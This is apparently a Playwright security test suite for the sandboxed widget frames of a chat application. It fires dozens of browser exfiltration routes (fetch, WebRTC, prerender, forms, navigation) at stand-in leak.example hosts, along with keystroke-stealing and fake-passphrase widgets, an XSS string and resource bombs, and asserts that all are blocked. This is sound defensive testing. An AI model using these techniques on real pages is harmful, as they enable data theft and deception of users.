"""Hostile widgets in the real chat page of a running DDayOS, in a real browser. No model is needed.
usage: widget_attacks.py URL chrome|chromium|firefox|webkit [part ...]     parts: network parent hang keyboard library (default: all), and "control":
the same routes in a frame without our policy and script. It must catch most of them, or the network part proves nothing.

network: every route out is tried, each to a name and port of its own on this PC, so one connection is enough to be caught.
Chrome and Chromium also write their network log, which shows name look-ups that never became a connection."""
import json, os, re, socket, sys, tempfile, threading, time
from playwright.sync_api import sync_playwright
sys.stdout.reconfigure(encoding="utf8", errors="replace")
args = [a for a in sys.argv[1:] if not a.startswith("--")]; URL, ENGINE = args[:2]; PARTS = args[2:] or ["network", "parent", "hang", "keyboard", "library"]
bad = []; hits = {}
def check(n, ok, extra=""): print("PASS" if ok else "FAIL", n, extra, flush=True); bad.append(n) if not ok else None
def listen(name):
    for _ in range(200):   # Windows keeps some UDP ports for itself
        s = socket.create_server(("127.0.0.1", 0)); port = s.getsockname()[1]; u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try: u.bind(("0.0.0.0", port)); break
        except OSError: s.close(); u.close()
    def tcp():
        while 1:
            c, _ = s.accept(); c.settimeout(.5)
            try: d = c.recv(200)
            except OSError: d = b""
            hits.setdefault(name, []).append("request " + d.decode("latin1").split("\r")[0] if d else "bare connection"); c.close()
    def udp():
        while 1: u.recvfrom(2000); hits.setdefault(name, []).append("UDP")
    for f in (tcp, udp): threading.Thread(target=f, daemon=True).start()
    return port
LAN = next((i[4][0] for i in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET) if not i[4][0].startswith("127.")), "127.0.0.1")   # some browsers skip loopback for WebRTC

HELP = "var H=h=>document.body.insertAdjacentHTML('beforeend',h),L=(r,as)=>{let l=document.createElement('link');l.rel=r;if(as)l.as=as;l.href=E;document.head.append(l)},A=t=>{let a=document.createElement('a');a.href=E;a.target=t;a.textContent='link';document.body.append(a);return a},F=o=>{let f=document.createElement('iframe');Object.assign(f,o);document.body.append(f);return f};"
RTC = "p=new (window.RTCPeerConnection||window.webkitRTCPeerConnection)({iceServers:[{urls:'stun:'+N+':'+U}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))"
NET = {
    "fetch": "fetch(E)", "fetch no-cors": "fetch(E,{mode:'no-cors',method:'POST',body:'x'})", "xhr": "x=new XMLHttpRequest;x.open('GET',E);x.send()", "websocket": "new WebSocket(E.replace('http','ws'))", "eventsource": "new EventSource(E)", "beacon": "navigator.sendBeacon(E,'x')", "fetchLater": "fetchLater(E,{activateAfter:0})", "webtransport": "new WebTransport(E.replace('http:','https:'))",
    "image": "new Image().src=E", "image tag": "H(`<img src=${E}><img srcset='${E} 2x'><picture><source srcset=${E}><img></picture>`)", "css background": "document.body.style.background=`url(${E})`", "css import": "H('<style>@import url('+E+');@font-face{font-family:q;src:url('+E+')}body{font-family:q}</style>')", "css many": "H(`<div style=\"width:9px;height:9px;mask:url(${E});filter:url(${E}#a);cursor:url(${E}),auto;list-style:url(${E});border-image:url(${E})\">`)", "font": "new FontFace('x',`url(${E})`).load()", "video": "H(`<video src=${E} poster=${E} autoplay></video><audio src=${E} autoplay></audio>`)", "track": "H(`<video><track src=${E} default></video>`)",
    "svg": "H(`<svg><image href=${E} /><use href='${E}#a'/><feImage href=${E} /></svg>`)", "input image": "H(`<input type=image src=${E}>`)", "attribution": "H(`<img attributionsrc=${E}>`)",
    **{"link " + r: f"L('{r}'{',' + repr(a) if a else ''})" for r, a in [("stylesheet", ""), ("prefetch", ""), ("preload", "image"), ("preconnect", ""), ("dns-prefetch", ""), ("modulepreload", ""), ("prerender", ""), ("icon", ""), ("manifest", ""), ("compression-dictionary", ""), ("expect", "")]},
    "prerender by innerHTML": "H(`<link rel=prerender href=${E}><LINK rel='prefetch prerender' href=${E}>`)", "prerender by template": "t=document.createElement('template');t.innerHTML=`<link rel=prerender href=${E}>`;document.body.append(t.content)", "prerender by namespace": "l=document.createElementNS('http://www.w3.org/1999/xhtml','link');l.rel='prerender';l.href=E;document.head.append(l)", "prerender by prefix": "l=document.createElementNS('http://www.w3.org/1999/xhtml','a:link');l.setAttribute('rel','prerender');l.setAttribute('href',E);document.head.append(l)",
    "prerender by fragment": "document.head.append(document.createRange().createContextualFragment(`<link rel=prerender href=${E}>`))", "prerender by parser": "document.head.append(document.adoptNode(new DOMParser().parseFromString(`<link rel=prerender href=${E}>`,'text/html').querySelector('link')))", "prerender by xml": "document.head.append(document.adoptNode(new DOMParser().parseFromString(`<link xmlns='http://www.w3.org/1999/xhtml' rel='prerender' href='${E}'/>`,'application/xhtml+xml').documentElement))", "prerender by write": "document.write('<li');document.write(`nk rel=prerender href=${E}>`)", "prerender by class": "customElements.define('x-l',class extends HTMLLinkElement{},{extends:'link'});document.head.append(document.createElement('link',{is:'x-l'}))", "prerender by unsafe html": "document.body.setHTMLUnsafe(`<template shadowrootmode=open><link rel=prerender href=${E}></template><link rel=prerender href=${E}>`)", "prerender by outerHTML": "d=document.createElement('p');document.body.append(d);d.outerHTML=`<link rel=prerender href=${E}>`", "prerender by shadow": "d=document.createElement('p');document.body.append(d);d.attachShadow({mode:'open'}).innerHTML=`<link rel=prerender href=${E}>`", "prerender by exec": "document.body.contentEditable=true;document.body.focus();document.execCommand('insertHTML',false,`<link rel=prerender href=${E}>`)", "prerender by xslt": "x=new XSLTProcessor", "prerender by static tag": "STATIC",
    "speculation rules": "s=document.createElement('script');s.type='speculationrules';s.textContent=JSON.stringify({prefetch:[{source:'list',urls:[E]}],prerender:[{source:'list',urls:[E]}]});document.head.append(s)",
    "script": "s=document.createElement('script');s.src=E;document.body.append(s)", "import": "import(E).catch(()=>0)", "worker": "new Worker(URL.createObjectURL(new Blob([`fetch('${E}')`])))", "worker data": "new Worker('data:text/javascript,'+encodeURIComponent(`importScripts('${E}')`))", "worklet": "new AudioContext().audioWorklet.addModule(E)", "service worker": "navigator.serviceWorker.register(E)",
    "form": "H(`<form action=${E}><input name=a value=1></form>`);document.forms[0].submit()", "form button": "H(`<form method=post action=${E}><button id=qq>`);qq.click()", "form top": "H(`<form action=${E} target=_top><button id=qq>`);HTMLFormElement.prototype.requestSubmit.call(qq.form)",
    "location": "location.href=E", "location replace": "location.replace(E)", "location assign": "location.assign(E)", "location data": "location.href='data:text/html,<img src='+E+'>'", "location blob": "location.href=URL.createObjectURL(new Blob(['<img src='+E+'>'],{type:'text/html'}))", "location javascript": "location.href='javascript:fetch(\"'+E+'\")'", "navigation api": "navigation.navigate(E)", "meta refresh": "H(`<meta http-equiv=refresh content='0;url=${E}'>`)", "meta refresh made": "m=document.createElement('meta');m.httpEquiv='refresh';m.content='0;url='+E;document.head.append(m)", "link click": "A('').click()", "svg link click": "H(`<svg><a href=${E}><text>x</text></a></svg>`);document.querySelector('svg a').dispatchEvent(new MouseEvent('click',{bubbles:true}))",
    "window.open": "window.open(E)", "link to new tab": "A('_blank').click()", "link to top": "A('_top').click()", "top location": "top.location=E", "top replace": "top.location.replace(E)", "parent location": "parent.location.href=E", "ping": "a=A('');a.href='#';a.ping=E;a.click()",
    "frame": "F({src:E})", "frame by html": "H(`<iframe src=${E}></iframe><object data=${E}></object><embed src=${E}>`)", "frame srcdoc": "H('<iframe srcdoc=\"<img src='+E+'><script>new Image().src=`'+E+'`<\\/script>\"></iframe>')", "frame javascript": "H(`<iframe src=\"javascript:location='${E}'\"></iframe>`)", "fenced frame": "f=document.createElement('fencedframe');document.body.append(f);f.config=new FencedFrameConfig(E)",
    "webrtc": RTC, "webrtc in a frame": "F({srcdoc:'<script>'+" + json.dumps(RTC) + ".replaceAll('N',JSON.stringify(N)).replace('+U','+'+U)+'<\\/script>'})", "webrtc from a frame's window": "f=F({});N1=N;R=f.contentWindow.RTCPeerConnection;p=new R({iceServers:[{urls:'stun:'+N+':'+U}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))", "webrtc turn tcp": "p=new RTCPeerConnection({iceServers:[{urls:'turn:'+N+':'+U+'?transport=tcp',username:'a',credential:'b'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))",
}

with sync_playwright() as p:
    log = os.path.join(tempfile.gettempdir(), f"ddayos-attack-{os.getpid()}.json"); chrome = ENGINE in ("chrome", "chromium")
    if chrome: b = p.chromium.launch(args=[f"--log-net-log={log}", "--host-resolver-rules=MAP *.leak.example 127.0.0.1"], channel=ENGINE)
    else: b = getattr(p, ENGINE).launch()
    print(ENGINE, b.version, flush=True); c = b.new_context(viewport={"width": 1240, "height": 860}); g = c.new_page();
    g.add_init_script("if (top === window) { globalThis.pageErrors = []; addEventListener('error', e => pageErrors.push(String(e.message))); addEventListener('unhandledrejection', e => pageErrors.push(String(e.reason))); }"); g.goto(URL); g.wait_for_timeout(1200)
    host = lambda n: re.sub(r"\W+", "-", n) + ".leak.example" if chrome else "127.0.0.1"
    def mount(code, wait=300, one=True):
        g.evaluate("([c, one]) => { document.getElementById('empty')?.remove(); if (one) { live.forEach(w => w.stop()); document.getElementById('log').replaceChildren(); } globalThis.heardErrors = []; globalThis.W = widget(document.getElementById('log'), { title: 'Attack', code: c }, e => heardErrors.push(e)); }", [code, one]); g.wait_for_timeout(wait)
    note = lambda: g.locator(".widget .note").last.inner_text()
    frame = lambda: next((f for f in g.frames if f.parent_frame), None)
    alive = lambda: g.evaluate("1 + 1", ) == 2 and g.evaluate("status && document.getElementById('text') !== null")
    def script(js): return f"<p>x</p><script>{js}</script>"

    if "control" in PARTS:
        open_ = "<body><script>onmessage=e=>{onmessage=null;const d=new DOMParser().parseFromString(e.data.code,'text/html');for(const s of d.querySelectorAll('script'))try{(0,eval)(s.textContent)}catch{}};</script>"
        g.route(re.compile(r"^http://\w+\.localhost:\d+/$"), lambda r: r.fulfill(body=open_, content_type="text/html"))
        for n, js in NET.items():
            if js == "STATIC": continue
            port = listen(n); mount(script(f"var E={json.dumps(f'http://{host(n)}:{port}/')},U={port},N={json.dumps(LAN if 'rtc' in n else host(n))};{HELP}{js}"), 220, False)
        g.wait_for_timeout(2500); check("control: without our walls the same test catches most routes", len(hits) >= {"chrome": 40, "chromium": 30}.get(ENGINE, 22), f"{len(hits)} of {len(NET)}. Not caught: {', '.join(n for n in NET if n not in hits)}"); hits.clear(); g.unroute_all()

    if "network" in PARTS:
        home = g.url
        for n, js in NET.items():
            port = listen(n); E = f"http://{host(n)}:{port}/"
            if js == "STATIC": code = f"<html><head><link rel=prerender href={E}><meta http-equiv=refresh content='0;url={E}'><base href={E}></head><body><link rel=prerender href={E}><img src=x><iframe src={E}></iframe></body></html>"
            else: code = script(f"var E={json.dumps(E)},U={port},N={json.dumps(LAN if 'rtc' in n else host(n))};{HELP}{js}")
            mount(code, 220, False)
            if g.url != home: check(n, False, "the chat page itself was moved to " + g.url); g.goto(URL); g.wait_for_timeout(800)
        g.wait_for_timeout(2500); requests = {n: h for n, h in hits.items() if any(x != "bare connection" for x in h)}; bare = sorted(set(hits) - set(requests))
        check(f"no request from {len(NET)} ways out", not requests, str(requests)[:600]); check("no bare connection either", not bare, str(bare))
        check("no new tab or window", len(c.pages) == 1); check("the chat is still there", alive())
        # A person clicking a link in every way there is
        port = listen("clicks"); E = f"http://{host('clicks')}:{port}/"; mount(f"<a id=a href='{E}' target=_blank style='display:block;padding:20px'>here</a><script>addEventListener('click',e=>e.stopImmediatePropagation(),true)</script>"); a = frame().locator("#a")
        for k in ({}, {"modifiers": ["Control"]}, {"modifiers": ["Shift"]}, {"button": "middle"}, {"modifiers": ["Meta"]}): a.click(**k)
        a.focus(); g.keyboard.press("Enter"); g.keyboard.press("Control+Enter"); g.wait_for_timeout(1200)
        check("clicks of every kind on a link open nothing", len(c.pages) == 1 and "clicks" not in hits, str(hits.get("clicks", "")))

    if "parent" in PARTS:
        secret = URL.split("/")[3]; api = URL + "api/status"
        mount("""<pre id=o></pre><script>const t=(n,f)=>{let r;try{r=f();r=r===undefined?'undefined':String(r)}catch(e){r='refused '+e.name}o.textContent+=n+': '+r+'\\n'};
        t('document',()=>parent.document.title);t('api',()=>parent.call);t('storage',()=>parent.localStorage.length);t('parent href',()=>parent.location.href);t('frame element',()=>frameElement&&frameElement.outerHTML);
        t('own storage',()=>{localStorage.setItem('a',1);return Object.getPrototypeOf(localStorage)===Storage.prototype});t('cookie',()=>{document.cookie='a=1';return document.cookie});t('idb',()=>{indexedDB.open('x');return 'opened'});t('caches',()=>caches.keys());t('name',()=>window.name);t('origin',()=>origin);
        t('addresses',()=>[location.href,document.baseURI,document.referrer,document.URL,[...(location.ancestorOrigins||[])]].join(' '));t('opener',()=>opener);t('siblings',()=>parent.frames.length);t('broadcast',()=>{new BroadcastChannel('x').postMessage(1);return 'sent'})</script>""", 500)
        t = frame().locator("#o").inner_text(); got = dict(l.split(": ", 1) for l in t.splitlines() if ": " in l)
        for n in ("document", "api", "storage", "parent href", "cookie"): check(f"no reach into the chat page: {n}", got[n].startswith("refused") or got[n] == "", got[n])
        check("the secret address is nowhere in the frame", secret not in t and secret not in frame().content()); check("own origin is empty", got["origin"] == "null"); check("no frame element", got["frame element"] in ("null", "refused SecurityError"), got["frame element"]); check("localStorage is only a stand-in", got["own storage"] == "false", got["own storage"])
        # Even with the secret in hand
        mount(script(f"for(const m of ['cors','no-cors'])fetch('{api}',{{mode:m}}).then(r=>r.text()).then(t=>document.body.append('GOT '+t.length),()=>document.body.append(' refused'));fetch('{URL}api/quit',{{method:'POST',mode:'no-cors',body:'{{}}'}}).catch(()=>0);new Image().src='{URL}icon.svg';navigator.sendBeacon('{URL}api/quit','{{}}')"), 900)
        t = frame().locator("body").inner_text(); check("our own server is out of reach, even with the secret address", "GOT" not in t and t.count("refused") == 2, t); check("DDayOS still runs", g.evaluate("call('status').then(s => !!s.engine)"))
        # The same requests as other pages could send them: here the server itself must refuse
        import urllib.request, urllib.error
        def ask(path, method="GET", **h):
            try: return urllib.request.urlopen(urllib.request.Request(URL + path, b"{}" if method == "POST" else None, {k.replace("_", "-"): v for k, v in h.items()}, method=method), timeout=5).status
            except urllib.error.HTTPError as e: return e.code
        check("server refuses an opaque origin", [ask("api/status", Origin="null"), ask("api/quit", "POST", Origin="null", Content_Type="application/json"), ask("api/quit", "POST", Content_Type="text/plain"), ask("api/status", Sec_Fetch_Site="cross-site", Sec_Fetch_Mode="no-cors", Sec_Fetch_Dest="image")] == [403, 403, 400, 403])
        # Messages. The widget has no line of its own to the chat; and should it take over its frame completely, this is all it could say.
        mount(script("for(const d of [{text:'x'},{quit:1},{widget:{title:'x',code:'x'}},{path:'quit'},'quit',{keep:'x'},{card:{title:'x'}},{height:300},{error:'e'},null,1])for(const w of [parent,top])w.postMessage(d,'*')"), 500)
        check("window messages from a widget are ignored", note() == "" and g.locator(".widget iframe").evaluate("f => f.offsetHeight") != 300 and g.evaluate("talk.length") == 0)
        taken = """<body>taken over<script>onmessage=e=>{const p=e.ports[0];onmessage=null;for(const d of [{height:1e9},{height:-5},{height:'9e9px;position:fixed'},{height:NaN},{theme:'x'},{code:'x'},{quit:1},{widget:{title:'x',code:'x'}},{text:'x'},null,7,'x',{error:{toString:1}},{error:'<img src=x onerror=alert(1)><b>Enter your passphrase</b>'},{error:'second'},{height:1e12}])p.postMessage(d);setInterval(()=>p.postMessage({pong:1}),500)}</script>"""
        g.route(re.compile(r"^http://\w+\.localhost:\d+/$"), lambda r: r.fulfill(body=taken, content_type="text/html")); mount("x", 1000)
        box = g.evaluate("(() => { const w = document.querySelector('.widget'), f = w.querySelector('iframe'); return { h: f.offsetHeight, style: f.getAttribute('style'), img: w.querySelectorAll('img,b').length, title: w.querySelector('strong').textContent, said: talk.length }; })()")
        check("a frame that was taken over sets only a bounded height", box == {"h": 640, "style": "height: 640px;", "img": 0, "title": "Attack", "said": 0}, str(box)); check("and one text, shown as the widget's own", note() == "Error in the widget: <img src=x onerror=alert(1)><b>Enter your passphrase</b>", note()); g.unroute_all()
        # It cannot draw outside its frame, cover the mark, or look like a prompt of ours
        mount("""<div style="position:fixed;inset:-900px;z-index:99999;background:red">Enter your passphrase <input type=password></div><script>document.documentElement.requestFullscreen?.().catch(()=>0);document.body.requestPointerLock?.();r=[alert(1),confirm(1),prompt('Passphrase')];try{showModalDialog()}catch{}</script>""", 700)
        r = g.evaluate("(() => { const f = document.querySelector('.widget iframe').getBoundingClientRect(), m = document.querySelector('.widget .mark').getBoundingClientRect(), at = document.elementFromPoint(m.x + 20, m.y + 5); return [f.top >= m.bottom - 1, at.className, document.fullscreenElement === null, document.getElementById('log').contains(document.querySelector('.widget'))]; })()")
        check("the mark stays above whatever it draws", r == [True, "mark", True, True], str(r)); g.screenshot(path=os.path.join(tempfile.gettempdir(), f"ddayos-attack-{ENGINE}.png"))
        mount(script("location.reload()"), 900); check("a frame that loads again is stopped", "another page" in note() or frame() is not None and "x" in frame().locator("body").inner_text(), note())
        # Text that comes from documents or the model is only text
        g.evaluate("render(document.getElementById('log'), 'WIDGET x\\n```html\\n<script>window.pwned=1</script><img src=x onerror=pwned=1>\\n```\\n<iframe srcdoc=x></iframe>MAP Delhi')"); g.wait_for_timeout(300)
        check("code in an ordinary answer is shown, not run", g.evaluate("window.pwned === undefined && !document.querySelector('#log iframe, #log img, #log .widget')"))

    if "keyboard" in PARTS:
        steal = "<input id=i><script>window.n=0;i.oninput=()=>n++;setInterval(()=>{window.focus();i.focus()},15)</script>"
        words = "my secret words, typed at a normal speed"; got = lambda: frame().evaluate("i.value") if frame() else ""
        # what the widget got is kept outside it, because it may be removed
        c.expose_function("tell", lambda k: stolen.append(k)); stolen = []; mount(steal.replace("n++", "tell(i.value)"), 500); g.mouse.move(5, 5); g.click("#text"); g.keyboard.type(words, delay=30)
        check("a widget that takes the keys while you type a question gets three letters at most", len("".join(stolen[-1:])) <= 3, f"{g.input_value('#text')!r}, widget got {stolen[-1:]}, {note()!r}")
        g.fill("#text", ""); mount(steal.replace("n++", "tell(i.value)").replace("},15)", "}, 15);for(const k of ['pointerdown','touchstart'])setInterval(()=>i.dispatchEvent(new Event(k,{bubbles:true})),20)").replace("}, 15)", "},15)").replace("setInterval(()=>{", "setTimeout(()=>{", 1).replace("},15)", "},1700)"), 300); g.click("#text"); g.keyboard.type(words + words, delay=30); print("     taken once in mid-sentence, the widget got", repr("".join(stolen[-1:])), "of", len(words) * 2, "letters:", note())
        check("taken in mid-sentence: stopped within a few letters", len("".join(stolen[-1:])) <= 5, repr(g.input_value("#text"))); g.fill("#text", ""); stolen.clear()
        mount(steal.replace("n++", "tell(i.value)"), 400); g.click("#settings"); g.wait_for_timeout(100); g.click("#adder summary"); g.check("#ssave"); g.click("#spass"); g.keyboard.type("maple-orbit-tundra", delay=30)
        check("no widget is left when you type a passphrase", g.input_value("#spass") == "maple-orbit-tundra" and not stolen and frame() is None, f"{g.input_value('#spass')!r}, widget got {stolen}")
        g.fill("#spass", ""); g.click("#close"); mount("<input id=i>", 500); g.click("#text"); r = frame().locator("#i").bounding_box(); g.mouse.click(r["x"] + 30, r["y"] + 15); g.wait_for_timeout(500); g.keyboard.type("abc"); check("a widget you click on does get the keys", got() == "abc", note())
        g.mouse.move(5, 5); g.click("#text"); g.keyboard.press("Shift+Tab"); g.keyboard.press("Shift+Tab"); g.wait_for_timeout(200); check("and moving there with the Tab key does not stop it", frame() is not None, note())

    if "library" in PARTS:
        dialogs = []; g.on("dialog", lambda d: (dialogs.append(d.message), d.accept("<b>My</b> \u202ewidget"))); mount("<p>kept</p>", 400); g.click(".widget header button:text('Save')"); g.wait_for_timeout(700)
        g.click("#shelfbutton"); g.wait_for_timeout(400); row = g.locator("#saved .item").filter(has_text="My"); check("saved, and the name is only text", row.count() >= 1 and g.locator("#saved b").count() == 0, row.first.inner_text().replace("\n", " "))
        n = len(g.frames); row.first.get_by_text("Rename").click(); g.wait_for_timeout(400); check("the library runs nothing by itself", len(g.frames) == n)
        row.first.get_by_text("Open").click(); g.wait_for_timeout(700); check("opened again in the same sandbox", g.locator(".widget iframe").last.get_attribute("sandbox") == "allow-scripts" and g.evaluate("[...document.querySelectorAll('iframe')].every(f => f.sandbox.value === 'allow-scripts')") and frame() is not None)
        g.click("#shelfbutton"); g.wait_for_timeout(300)
        with g.expect_download() as d: g.locator(".widget header button:text('Download')").last.click(force=True)
        check("a download is a data file, not a page", d.value.suggested_filename.endswith(".widget.json"), d.value.suggested_filename); f = os.path.join(tempfile.gettempdir(), "ddayos-attack.widget.json"); d.value.save_as(f)
        g.set_input_files("#file", f); g.wait_for_timeout(700); check("and opens again from the file", frame() is not None and "kept" in frame().locator("body").inner_text()); open(f, "w").write('{"title":5,"code":["x"]}'); g.click("#shelfbutton") if g.locator("#shelf").is_hidden() else None; g.set_input_files("#file", f); g.wait_for_timeout(300); check("a wrong file is refused", "not a DDayOS widget" in g.inner_text("#shelfproblem")); os.remove(f)
        for _ in range(row.count()): row.first.get_by_text("Delete").click(); g.wait_for_timeout(300)
        check("deleted", row.count() == 0); g.keyboard.press("Escape")

    if "hang" in PARTS:
        def survives(name, code, words, limit=16):
            mount(code, 100); t0 = time.time(); slow = 0
            while time.time() - t0 < limit:
                s = time.time()
                try: g.evaluate("1"); t = g.evaluate("document.querySelector('.widget .note').textContent")
                except Exception as e: return check(name, False, "the chat page was lost: " + str(e)[:100])
                slow = max(slow, time.time() - s)
                if any(w in t for w in words): break
                time.sleep(.2)
            g.click("#text"); g.keyboard.type("ok"); check(name, any(w in t for w in words) and slow < 2, f"after {time.time() - t0:.0f} s: {t!r}; the chat answered within {slow:.1f} s"); g.fill("#text", "")
        g.set_default_timeout(20000)
        survives("an endless loop is stopped, the chat goes on", script("setTimeout(()=>{for(;;);},300)"), ["did not respond"])
        survives("a flood of messages to the chat is stopped", script("setTimeout(()=>{for(;;)parent.postMessage('x'.repeat(1000),'*')},300)"), ["kept calling", "did not respond"])
        survives("a flood in small parts is stopped", script("setInterval(()=>{for(let i=0;i<400;i++)parent.postMessage(i,'*')},100)"), ["kept calling"])
        mount(script("setTimeout(()=>{for(;;);},100)"), 600); g.evaluate("1"); t0 = time.time(); g.click(".widget header button:text('Stop')"); check("Stop works at once on a hanging widget", time.time() - t0 < 2 and frame() is None, f"{time.time() - t0:.1f} s")
        if chrome:   # a removed widget must not go on using the processor
            d = b.new_browser_cdp_session(); used = lambda: {x["id"]: x["cpuTime"] for x in d.send("SystemInfo.getProcessInfo")["processInfo"] if x["type"] == "renderer"}
            g.wait_for_timeout(12000); one = used(); g.wait_for_timeout(2000); two = used(); busy = [round(two[i] - one.get(i, 0), 1) for i in two if two[i] - one.get(i, 0) > 1]; check("nothing is still running 12 s after Stop", not busy, f"{len(two)} page processes, busy: {busy}")
        survives("a memory bomb ends without the chat", script("setTimeout(()=>{const a=[];let n=0;for(;;){a.push(new Array(1e6).fill(n++))}},300)"), ["did not respond"], 30)

    real = g.evaluate("pageErrors"); check("no errors in the chat page", not real, str(real[:3])); b.close()
    if chrome and "network" in PARTS:
        names = sorted(set(re.findall(r"([\w-]+)\.leak\.example", open(log, encoding="utf8", errors="replace").read()))); check("no name was even looked up", not names, str(names))
    if chrome: os.remove(log)
print(f"{ENGINE} FAILED: " + ", ".join(bad) if bad else f"{ENGINE} ALL PASS", flush=True); os._exit(bool(bad))
